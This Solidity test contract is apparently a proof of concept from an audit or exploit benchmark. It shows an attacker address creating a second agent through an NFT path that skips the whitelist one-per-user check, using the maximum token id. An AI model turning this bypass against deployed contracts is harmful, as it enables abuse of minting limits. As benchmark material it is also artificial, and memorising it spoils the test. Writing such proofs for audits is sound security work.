// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L08_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker = address(0xBEEF);

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");

        // First agent through the whitelist path (consumes the one-per-user slot)
        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(pid1, "prop1", address(0), "url1", 1);
        assertTrue(req1 != bytes32(0), "first agent failed");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), uint256(2), "whitelist not Pickup");

        // Second agent through createAgentWithNFT using max tokenId; no whitelist status check
        vm.prank(attacker);
        bytes32 req2 = blueprint.createAgentWithNFT(pid2, "prop2", address(0), "url2", type(uint256).max);
        assertTrue(req2 != bytes32(0), "bypass failed: second agent not created");
    }
}
